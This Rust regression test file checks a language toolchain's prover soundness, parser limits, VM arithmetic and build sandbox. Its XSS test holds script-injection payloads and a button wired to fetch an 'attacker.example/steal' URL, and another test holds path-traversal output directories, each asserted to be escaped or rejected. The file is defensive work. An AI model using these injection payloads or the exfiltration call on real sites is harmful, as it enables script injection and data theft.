//! Adversarial soundness, security, and robustness regression suite covering every
//! PoC reported in the v0.5.0 stress-test report.

use crate::domains::{game, mesh3d, web};
use crate::ir;
use crate::json::parse_json;
use crate::mcp::{dispatch_tool, handle_jsonrpc_line};
use crate::parser::parse;
use crate::printer::{format_program, pack_ai, unpack_ai};
use crate::prover::ProofStatus;
use crate::prune::distill_program;
use crate::types::verify_program;
use crate::vm::{run_program, Value};

fn check(src: &str) -> crate::types::VerificationReport {
    let p = parse(src).unwrap_or_else(|e| panic!("parse failed for:\n{}\nerr: {}", src, e));
    verify_program(&p)
}

#[test]
fn c1_fm_float_epsilon_soundness() {
    let r = check("prove fm_float_eps(x: float[-0.0000001..1]) { x >= 0 }");
    assert_eq!(r.proved_count(), 0, "C1: false theorem must NOT be PROVED: {:?}", r.proofs);

    let r2 = check(
        "prove bs_eps(x: float[-1..1]) { (if x > 0 && x < 0.5 { x } else { 1 }) >= 0.000001 }",
    );
    assert_eq!(r2.proved_count(), 0, "C1 variant: BranchSplit false theorem must NOT be PROVED: {:?}", r2.proofs);
}

#[test]
fn c2_int_fractional_coefficients_soundness() {
    let r = check("prove int_frac_coeff(x: int) pre x >= 1 { 0.5 * x >= 1 }");
    assert_eq!(r.proved_count(), 0, "C2a: 0.5*x >= 1 for x>=1 must NOT be PROVED: {:?}", r.proofs);

    let r2 = check("prove int_lt_half(x: int) pre x < 0.5 { x < 0 }");
    assert_eq!(r2.proved_count(), 0, "C2b: x < 0.5 => x < 0 (x=0 counterexample) must NOT be PROVED: {:?}", r2.proofs);
}

#[test]
fn c3_tiny_coeff_not_zero() {
    let r = check("prove tiny_coeff(x: float) { x * 0.0000000000001 == 0 }");
    assert_eq!(r.proved_count(), 0, "C3a: x * 1e-13 == 0 must NOT be PROVED: {:?}", r.proofs);

    let r2 = check("prove neg_tiny() { 0 - 0.0000000000001 < 0 }");
    assert_eq!(r2.refuted_count(), 0, "C3b: true theorem 0 - 1e-13 < 0 must NOT be REFUTED: {:?}", r2.proofs);
    assert_eq!(r2.proved_count(), 1, "C3b: true theorem 0 - 1e-13 < 0 should be PROVED: {:?}", r2.proofs);
}

#[test]
fn c4_interval_and_bnb_no_tolerance() {
    let r = check("prove eq_tol(x: float[0..0.000000001]) { x == 0 }");
    assert_eq!(r.proved_count(), 0, "C4a: x in [0, 1e-9] does not prove x == 0: {:?}", r.proofs);

    let r2 = check("prove bnb_tol(x: float[0.1..1]) { (x - 0.3) * (x - 0.3) >= 0.0000001 }");
    assert_eq!(r2.proved_count(), 0, "C4b: (x-0.3)^2 >= 1e-7 is FALSE at x=0.3: {:?}", r2.proofs);
}

#[test]
fn c5_exact_integer_constant_folding() {
    let r = check("prove big(x: int) { 9007199254740993 == 9007199254740992 }");
    assert_eq!(r.proved_count(), 0, "C5a: 2^53+1 == 2^53 must NOT be PROVED: {:?}", r.proofs);

    let r2 = check("prove f64_round() { 10000000000000000 + 1 == 10000000000000000 }");
    assert_eq!(r2.proved_count(), 0, "C5b: 1e16+1 == 1e16 must NOT be PROVED: {:?}", r2.proofs);
}

#[test]
fn c6_postcondition_checks_early_return() {
    let src = "fn f(x: int[0..10]) -> int post result >= 0 { if x > 5 { return -1 } x }\nfn main() { out f(7) }";
    let r = check(src);
    assert!(
        r.refuted_count() > 0,
        "C6: early return -1 must be REFUTED against post result >= 0: {:?}",
        r.proofs
    );
    assert!(
        r.proofs.iter().any(|p| p.label.contains("postcondition") && p.status == ProofStatus::Refuted),
        "C6: postcondition proof record must record Refuted on early return: {:?}",
        r.proofs
    );
}

#[test]
fn c7_loop_invariants_inductive_and_post_loop_havoc() {
    let src = "fn main() { mut x = 0\n for i in 0..10 inv x >= 0 { x = x - 1 }\n assert x >= 0, \"x must be nonnegative\"\n out x }";
    let r = check(src);
    assert!(
        r.proofs.iter().any(|p| p.status != ProofStatus::Proved),
        "C7a: non-inductive for loop invariant must NOT be PROVED: {:?}",
        r.proofs
    );
    assert!(
        r.proofs.iter().all(|p| !(p.label.contains("assert") && p.status == ProofStatus::Proved)),
        "C7a: assert after mutating loop must NOT be PROVED from stale x=0: {:?}",
        r.proofs
    );

    let src2 = "fn main() { mut x = 5\n while x > 0 inv x >= 3 { x = x - 1 }\n out x }";
    let r2 = check(src2);
    assert!(
        r2.proofs.iter().any(|p| p.status != ProofStatus::Proved),
        "C7b: non-inductive while invariant x >= 3 must NOT be PROVED: {:?}",
        r2.proofs
    );
}

#[test]
fn c8_unit_prefix_scaling_and_comparison() {
    let r = check("prove kj_scale(x: float[0..2] kJ) { x <= 1500J }");
    assert_eq!(r.proved_count(), 0, "C8a: 2kJ <= 1500J is FALSE: {:?}", r.proofs);

    let r2 = check("fn cap(x: float[0..2] kJ) -> float J post result <= 2J { x }");
    assert!(
        r2.proofs.iter().all(|p| !(p.label.contains("postcondition") && p.status == ProofStatus::Proved)),
        "C8b: 2kJ <= 2J postcondition is FALSE: {:?}",
        r2.proofs
    );

    let r3 = check("prove kj_eq() { 1kJ == 1000 }");
    assert!(r3.has_errors(), "C8c: comparing 1kJ with dimensionless 1000 must emit unit error: {:?}", r3.diagnostics);
}

#[test]
fn c9_distill_preserves_semantics() {
    let src = "fn main() { mut a = 1\n let b = a\n a = 5\n out b }";
    let p = parse(src).unwrap();
    let orig = run_program(&p).unwrap();
    let d = distill_program(&p, src);
    let dist = run_program(&d.distilled).unwrap();
    assert_eq!(orig.outputs, vec!["1"]);
    assert_eq!(dist.outputs, vec!["1"], "C9a: distill changed output! distilled:\n{}", format_program(&d.distilled));

    let src2 = "fn classify(x: float[-0.0000001..1]) -> int { if x < 0 { out 111 } 0 }\nfn main() { out classify(-0.00000005) }";
    let p2 = parse(src2).unwrap();
    let orig2 = run_program(&p2).unwrap();
    let d2 = distill_program(&p2, src2);
    let dist2 = run_program(&d2.distilled).unwrap();
    assert_eq!(orig2.outputs, dist2.outputs, "C9b: distill removed live branch! distilled:\n{}", format_program(&d2.distilled));
}

#[test]
fn c10_dos_guards_modpow_and_depth() {
    // modpow with modulus 0 must return error, not panic
    let args = crate::json::Json::obj(vec![
        ("op", crate::json::Json::s("modpow")),
        ("args", crate::json::Json::Arr(vec![
            crate::json::Json::s("2"),
            crate::json::Json::s("10"),
            crate::json::Json::s("0"),
        ])),
    ]);
    let (msg, is_err) = dispatch_tool("aleph_math", &args);
    assert!(is_err && msg.contains("non-zero"), "C10: modpow(..., 0) should return clean Err, got: {}", msg);

    // 10,000-term `+` chain must return clean error instead of stack overflow
    let long_add = format!("fn main() {{ out {} }}", vec!["1"; 10_000].join(" + "));
    assert!(parse(&long_add).is_err(), "C10: 10k '+' chain should hit parse depth cap cleanly");

    // 5,000 nested parens
    let parens = format!("fn main() {{ out {}1{} }}", "(".repeat(5_000), ")".repeat(5_000));
    assert!(parse(&parens).is_err(), "C10: 5k nested parens should hit parse depth cap cleanly");

    // 200,000 nested JSON '['
    let deep_json = "[".repeat(200_000);
    assert!(parse_json(&deep_json).is_err(), "C10: 200k nested '[' JSON should error cleanly");
}

#[test]
fn h1_html_emitters_escape_xss_and_emit_helpers() {
    let src = r#"
fn helper(v: int) -> int { v * 2 + 1 }
app "XSS Test" {
  state note: str = "</script><script>alert('XSS-1')</script>"
  state val: int = 1
  action bump() { val = helper(val) }
  ui {
    stat("S", value: val, unit: "' + (globalThis.PWNED = 'XSS-2') + '")
    slider("B", bind: "balance;alert('XSS-3')//", min: 0, max: 10)
    btn("Evil", on_click: fetch("https://attacker.example/steal"))
    btn("Safe", on_click: bump())
  }
}
"#;
    let p = parse(src).unwrap();
    let r = verify_program(&p);
    let fns: Vec<_> = p.items.iter().filter_map(|i| match i { crate::ast::Item::Fn(f) => Some(f.clone()), _ => None }).collect();
    let d = p.items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap();
    let html = web::build_web_html_with_fns(d, &r, &fns);
    assert!(!html.contains("</script><script>alert"), "H1: raw </script> leaked into HTML");
    assert!(!html.contains("globalThis.PWNED = 'XSS-2'"), "H1: unescaped stat unit");
    assert!(!html.contains("S.balance;alert"), "H1: unescaped slider bind");
    assert!(!html.contains("fetch("), "H1: arbitrary on_click fetch() leaked");
    assert!(html.contains("onclick=\"bump()\""), "H1: declared action should still wire up");
    assert!(html.contains("function helper(v)"), "H1: helper fn must be emitted into HTML JS");

    // Game and mesh CSS accent injection
    let gsrc = "game \"G\" { accent: \"red}</style><script>alert('XSS')</script><style>\" }";
    let gp = parse(gsrc).unwrap();
    let gr = verify_program(&gp);
    let gd = gp.items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap();
    let ghtml = game::build_game_html(gd, &gr);
    assert!(!ghtml.contains("<script>alert('XSS')"), "H1: game accent XSS leaked");

    let msrc = "mesh \"M\" { accent: \"red}</style><script>alert('XSS')</script><style>\"\n shape: sphere(1) }";
    let mp = parse(msrc).unwrap();
    let mr = verify_program(&mp);
    let md = mp.items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap();
    let mesh = mesh3d::build_mesh(md);
    let rep = mesh.inspect();
    let mhtml = mesh.to_viewer_html(&mr, &rep);
    assert!(!mhtml.contains("<script>alert('XSS')"), "H1: mesh accent XSS leaked");
}

#[test]
fn h2_mcp_build_sandbox_and_no_overwrite() {
    let args = crate::json::Json::obj(vec![
        ("code", crate::json::Json::s("app \"pwn\" { ui { text(\"hi\") } }")),
        ("out_dir", crate::json::Json::s("../../escape_dir")),
    ]);
    let (msg, is_err) = dispatch_tool("aleph_build", &args);
    assert!(is_err && msg.contains(".."), "H2: traversal must be rejected, got: {}", msg);

    let abs_args = crate::json::Json::obj(vec![
        ("code", crate::json::Json::s("app \"pwn\" { ui { text(\"hi\") } }")),
        ("out_dir", crate::json::Json::s("/tmp/aleph_should_block_outside")),
    ]);
    let (msg2, is_err2) = dispatch_tool("aleph_build", &abs_args);
    assert!(is_err2 && msg2.contains("escapes"), "H2: out-of-root absolute dir must be rejected, got: {}", msg2);
}

#[test]
fn h3_vm_exact_int_and_bigint_semantics() {
    let p = parse("fn half(a: int) -> int { a / 2 }\nfn main() { out half(7)\n out 9007199254740993\n out fib_exact(100)\n out is_prime(2305843009213693951)\n out gcd(9007199254740993, 3) }").unwrap();
    let res = run_program(&p).unwrap();
    assert_eq!(res.outputs[0], "3", "H3: int division half(7) must be 3");
    assert_eq!(res.outputs[1], "9007199254740993", "H3: exact i64 literal preserved");
    assert_eq!(res.outputs[2], "354224848179261915075", "H3: exact fib_exact(100)");
    assert_eq!(res.outputs[3], "true", "H3: M61 is prime");
    assert_eq!(res.outputs[4], "3", "H3: gcd(2^53+1, 3) == 3");

    let ov = parse("fn main() { out 9223372036854775807 + 1 }").unwrap();
    assert!(run_program(&ov).is_err(), "H3: i64::MAX + 1 must trap with overflow error");
}

#[test]
fn h4_refinements_enforced_and_empty_range_rejected() {
    let src = "fn fact(n: int[0..12]) -> int { if n <= 1 { 1 } else { n * fact(n - 1) } }\nfn main() { out fact(25) }";
    let r = check(src);
    assert!(r.has_errors(), "H4: fact(25) violates int[0..12]");

    let src_neg = "fn fact(n: int[0..12]) -> int { 1 }\nfn main() { out fact(0 - 5) }";
    let r_neg = check(src_neg);
    assert!(r_neg.has_errors(), "H4: fact(-5) violates int[0..12]");

    let src_empty = "prove bad(x: int[5..1]) { x == 42 }";
    let r_empty = check(src_empty);
    assert!(r_empty.has_errors(), "H4: empty range int[5..1] must be rejected with error");
    assert_eq!(r_empty.proved_count(), 0, "H4: empty range must NOT vacuously prove x == 42");
}

#[test]
fn h5_fmt_and_pack_roundtrip_floats() {
    let src = "fn main() {\n  let g = 1e300\n  let h = 1.0\n  out g\n  out h\n}\n";
    let p = parse(src).unwrap();
    let fmted = format_program(&p);
    let reparsed = parse(&fmted).unwrap_or_else(|e| panic!("H5: fmt output unparseable:\n{}\nerr: {}", fmted, e));
    assert!(fmted.contains("1e300") || fmted.contains("1e+300"), "H5: expected scientific float: {}", fmted);
    assert!(fmted.contains("1.0"), "H5: expected 1.0 float: {}", fmted);
    let packed = pack_ai(&reparsed);
    let unpacked = unpack_ai(&packed).unwrap();
    let res = run_program(&unpacked).unwrap();
    assert_eq!(res.outputs.len(), 2);
}

#[test]
fn h6_linearity_alias_loop_and_branch() {
    let src1 = "fn consume(h: own int) -> int { h }\nfn main() { let h: own int = 1\n let g = h\n consume(h)\n consume(g) }";
    assert!(check(src1).has_errors(), "H6a: alias double-consume must be rejected");

    let src2 = "fn consume(h: own int) -> int { h }\nfn main() { let h: own int = 1\n for i in 0..3 { consume(h) } }";
    assert!(check(src2).has_errors(), "H6b: consuming outer own var in loop must be rejected");

    let src3 = "fn consume(h: own int) -> int { h }\nfn f(c: bool) { let h: own int = 1\n if c { consume(h) } }";
    assert!(check(src3).has_errors(), "H6c: consuming own var on only one branch must be rejected");
}

#[test]
fn h7_mutual_recursion_rejected() {
    let src = "fn ping(n: int) -> int decreases n { pong(n) }\nfn pong(n: int) -> int decreases n { ping(n) }";
    let r = check(src);
    assert!(
        r.diagnostics.iter().any(|d| d.code == "E211"),
        "H7: mutual recursion SCC must be rejected with E211: {:?}",
        r.diagnostics
    );
    // Also confirm IR1 sees the SCC
    let p = parse(src).unwrap();
    let ir_rep = ir::optimize_and_validate(&ir::lower_program(&p));
    assert!(!ir_rep.scc_cycles.is_empty());
}

#[test]
fn m1_and_m6_mesh_winding_clamps_and_empty() {
    for path in ["examples/sculta_gridfinity.al", "examples/sculta_gear.al"] {
        let src = std::fs::read_to_string(path).unwrap();
        let p = parse(&src).unwrap();
        for item in &p.items {
            if let crate::ast::Item::Domain(d) = item {
                if d.kind == crate::ast::DomainKind::Mesh {
                    let mesh = mesh3d::build_mesh(d);
                    let rep = mesh.inspect();
                    assert_eq!(rep.flipped_edges, 0, "M1: {} had flipped half-edges: {}", path, rep.summary_line());
                    assert!(rep.consistent_winding && rep.watertight, "M1: {} not consistently watertight: {}", path, rep.summary_line());
                }
            }
        }
    }

    let hi_res = parse("mesh \"R\" { resolution: 2000\n shape: sphere(1) }").unwrap();
    let hd = hi_res.items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap();
    let hr = mesh3d::build_mesh(hd).inspect();
    assert!(!hr.warnings.is_empty(), "M6: resolution 2000 must emit clamp warning");

    let empty = parse("mesh \"E\" { shape: sphere(0) }").unwrap();
    let ed = empty.items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap();
    let er = mesh3d::build_mesh(ed).inspect();
    assert!(!er.bed_fit && !er.watertight && er.tris == 0, "M6: sphere(0) must NOT report bed=FIT or WT=ok: {}", er.summary_line());
}

#[test]
fn m2_string_concat_cap_prevents_oom() {
    let src = "fn main() { mut s = \"a\"\n for i in 0..40 { s = s + s }\n out len(s) }";
    let p = parse(src).unwrap();
    let err = run_program(&p).unwrap_err();
    assert!(err.to_lowercase().contains("limit") || err.to_lowercase().contains("cap") || err.to_lowercase().contains("exceed"), "M2: expected clean cap error, got: {}", err);
}

#[test]
fn m4_unpack_no_blank_line_after_header() {
    let p = unpack_ai("@ALC1\nλmain(){⊳1/0}").unwrap();
    assert_eq!(p.items.len(), 1, "M4: @ALC1 without blank line must decode 1 item");
    assert!(unpack_ai("@ALC1\nfoo,bar\n").is_err() || unpack_ai("@ALC1\nfoo,bar").is_err(), "M4: symbol table with missing body must fail");
}

#[test]
fn m5_jsonrpc_batch_overflow_and_notification_id() {
    let empty = handle_jsonrpc_line("[]").unwrap();
    assert!(empty.contains("-32600"), "M5: empty batch must return -32600: {}", empty);

    let batch = handle_jsonrpc_line("[1,2,3]").unwrap();
    let v = parse_json(&batch).unwrap();
    assert_eq!(v.as_arr().unwrap().len(), 3, "M5: batch [1,2,3] must return array of 3 errors: {}", batch);

    let ov = handle_jsonrpc_line("{\"jsonrpc\":\"2.0\",\"id\":1e999,\"method\":\"ping\"}").unwrap();
    assert!(ov.contains("-32700"), "M5: id:1e999 must be parse error, not null echo: {}", ov);

    let notif = handle_jsonrpc_line("{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"notifications/initialized\"}").unwrap();
    assert!(notif.contains("-32600"), "M5: notification with id must return -32600: {}", notif);
}

#[test]
fn m7_fib25_runs_within_default_budget() {
    let p = parse("fn fib(n: int) -> int { if n <= 1 { n } else { fib(n - 1) + fib(n - 2) } }\nfn main() { out fib(25) }").unwrap();
    let res = run_program(&p).unwrap();
    assert_eq!(res.outputs, vec!["75025"]);
}

#[test]
fn low_findings_regressions() {
    // fib_u128(186) fits in u128
    assert_eq!(crate::math::foundational::fib_u128(186).unwrap(), 332825110087067562321196029789634457848u128);

    // UTF-8 lexer diagnostic
    let e = parse("let é = 1").unwrap_err().to_string();
    assert!(e.contains('é'), "LOW: expected UTF-8 char 'é' in error, got: {}", e);

    // "a" + 1 type error
    assert!(check("fn main() { out \"a\" + 1 }").has_errors(), "LOW: \"a\" + 1 should be a type error");

    // [1, 2, 3][5] compile-time bounds error
    assert!(check("fn main() { out [1, 2, 3][5] }").has_errors(), "LOW: [1,2,3][5] should fail at compile time");

    // x ^ (0 - 1) >= 1 over [0..1] must NOT be PROVED (undefined at x=0)
    let r = check("prove inv_pos(x: float[0..1]) { x ^ (0 - 1) >= 1 }");
    assert_eq!(r.proved_count(), 0, "LOW: x^-1 >= 1 over [0..1] must NOT be PROVED: {:?}", r.proofs);

    // STEP header version
    let mesh = mesh3d::build_mesh(
        parse("mesh \"T\" { shape: sphere(1) }").unwrap().items.iter().find_map(|i| match i { crate::ast::Item::Domain(d) => Some(d), _ => None }).unwrap()
    );
    let step = crate::domains::cad_export::export_step_faceted(&mesh);
    assert!(step.contains("aleph-0.6"), "LOW: STEP header must say aleph-0.6");

    // Value::Int check sanity
    let r_int = run_program(&parse("fn main() { 42 }").unwrap()).unwrap();
    assert!(matches!(r_int.value, Value::Int(42)));
}
